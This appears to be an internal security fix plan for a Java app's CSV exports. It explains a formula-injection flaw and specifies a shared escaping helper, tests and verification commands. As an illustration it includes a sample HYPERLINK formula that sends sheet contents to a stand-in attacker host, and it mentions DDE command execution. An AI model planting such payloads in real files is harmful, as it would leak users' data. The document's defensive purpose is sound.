# 009 — CSV formula injection in both exports

- **Written against:** commit `1a09731`, branch `main`
- **Tier:** 1 · **Effort:** S · **Risk:** low · **Confidence:** HIGH

## Why this matters

Both CSV exports quote correctly for *CSV parsing* and do nothing about *formula
evaluation*. `LibraryController.java:65`:

```java
private String row(String s){return "\""+Objects.toString(s,"").replace("\"","\"\"").replaceAll("[\\r\\n]+"," ")+"\"";}
```

`AgentWorkspaceController.java:167` is the same helper under a different name:

```java
private static String csv(String value){return "\""+(value==null?"":value.replace("\"","\"\"").replaceAll("[\\r\\n]+"," "))+"\"";}
```

Doubling quotes and stripping newlines is right for a parser and irrelevant to Excel,
which evaluates a cell beginning `=`, `+`, `-`, `@`, tab or CR as a formula **even when the
field was quoted**.

The values are not user-authored. They come from scraped publisher pages, OpenAlex and
PubMed records, Zotero libraries, uploaded spreadsheets, and LLM output — the whole point
of the product is that it ingests text from elsewhere. A paper titled

```
=HYPERLINK("https://evil.example/?d="&A1,"open")
```

lands in `library.csv` (`LibraryController.java:64`) or `research-agent-table.csv` and
exfiltrates the researcher's sheet contents when opened. A DDE payload can prompt for
command execution — on whatever machine opens the file, which need not be the machine
running Syntheos.

## Scope

**In scope:** `web/LibraryController.java` (`row`), `web/AgentWorkspaceController.java`
(`csv`), and a test for whichever shared helper they end up calling.

**Out of scope:**
- The BibTeX export (`bib.create(papers)`). BibTeX is not evaluated by a spreadsheet.
- Changing the CSV column sets or headers.
- `tools/validate_corpus.py`'s CSV expectations — plan 018.
- Anything else in these two controllers. Both are large and have other problems
  (plan 019); fix only these two methods.

## Steps

### 1. Put the escaping in one place

Two byte-identical helpers in two controllers is how they drift. Add one static helper —
alongside the Java `webLink` helper from plan 008 if that landed, otherwise a small
`web/Csv.java`:

```java
/** One CSV field: quoted for parsers, and defused for spreadsheets that evaluate formulas. */
public static String field(String value){
    String s=java.util.Objects.toString(value,"").replaceAll("[\\r\\n]+"," ");
    if(!s.isEmpty()&&"=+-@\t".indexOf(s.charAt(0))>=0)s="'"+s;
    return "\""+s.replace("\"","\"\"")+"\"";
}
```

Order matters and is easy to get wrong: prefix the apostrophe **before** doubling the
quotes, and strip newlines **before** testing the first character — otherwise a value
beginning `"\n="` slips through.

The leading apostrophe is the conventional defusal: Excel and Google Sheets both treat it
as "this is text", and it is not shown in the cell. A leading space also works but is
visible and survives into copy-paste.

### 2. Replace both call sites

Point `LibraryController.row` and `AgentWorkspaceController.csv` at the shared helper, or
delete them and call it directly. Keep the method names if other code in those classes uses
them — `row` is called six times on one line at `LibraryController.java:64`.

### 3. Check the exports still parse

The apostrophe changes the byte content of the file, so confirm nothing downstream was
relying on exact output. `tools/validate_corpus.py` and `tools/BibliographyCheck.java` both
read exports; both are orphaned (plan 018) but run the suite anyway.

## Done criteria

```bash
cd /Users/shoaib/Desktop/projects/Syntheos-github
export JAVA_HOME=/opt/homebrew/opt/openjdk@17 PATH=/opt/homebrew/opt/openjdk@17/bin:$PATH

# Exactly one implementation of CSV field escaping remains:
grep -rn 'replace("\\"","\\"\\"")' src/main/java/ | wc -l    # => 1

./mvnw -B test 2>&1 | grep "Tests run:"    # => 0 failures
python3 tools/run_regressions.py; echo $?   # => 0
```

With the app running and at least one paper in the library:

```bash
curl -s 'http://127.0.0.1:8080/api/library/export?format=csv' -o /tmp/syn-library.csv
python3 -c "
import csv
rows=list(csv.reader(open('/tmp/syn-library.csv')))
print('header:', rows[0])
bad=[(i,c) for i,r in enumerate(rows) for c in r if c[:1] in '=+-@\t']
assert not bad, f'cells still start with a formula character: {bad[:3]}'
print(len(rows)-1, 'data rows, no cell starts with a formula character')
"
```

The file must still be valid CSV — `csv.reader` parsing it without error is half the
assertion, and no formula-leading cell is the other half.

## Test plan

Write the test beside whichever class holds the helper, following the house pattern —
read `src/test/java/dev/litreview/service/HostedVideoTest.java` first (pure static method,
string in / string out, 20 lines). Plain JUnit 5, static `Assertions.*`, package-private,
sentence-style method names, compressed formatting, no mock library.

Cases:
1. `defusesEveryFormulaLeadIn` — `=1+1`, `+1`, `-1`, `@SUM(A1)`, `\tx` each come back with
   a leading `'` inside the quotes.
2. `leavesOrdinaryTextAlone` — `A study of p53`, `10.1234/abc`, `` (empty), `null` →
   no apostrophe added.
3. `stillEscapesEmbeddedQuotes` — `He said "yes"` → `"He said ""yes"""`.
4. `stripsNewlinesBeforeTestingTheFirstCharacter` — a value starting `"\n="` must still be
   defused. **This is the ordering regression test**; write it even though it looks obscure,
   because the natural implementation gets it wrong.
5. `survivesARoundTripThroughACsvParser` — build a row from hostile values, parse it back
   with a real CSV reader, assert the values match apart from the leading apostrophe.

Case 4 is the one that justifies the test file existing. Do not drop it.

## Maintenance note

- Any future export format needs the same thought. TSV has the identical problem; JSON and
  BibTeX do not.
- The apostrophe is visible if a downstream consumer reads the CSV programmatically rather
  than in a spreadsheet. If anyone later reports "titles have a stray quote", the answer is
  that it is deliberate — note that in the helper's javadoc so the next reader does not
  "fix" it.
- Watch in review: a new CSV-building loop that concatenates fields directly instead of
  going through the helper. `LibraryController.java:64` builds a whole row inline on one
  line, which is exactly the shape that invites it.

## If something unexpected is true, stop

- If `tools/validate_corpus.py` or `BibliographyCheck` fails on the new output, report the
  assertion rather than reverting the escaping — those checks are orphaned and may be
  asserting exact bytes.
- If a paper title in the live library already starts with `=`, mention it in the report.
  It is almost certainly innocent, but it means the path is live.
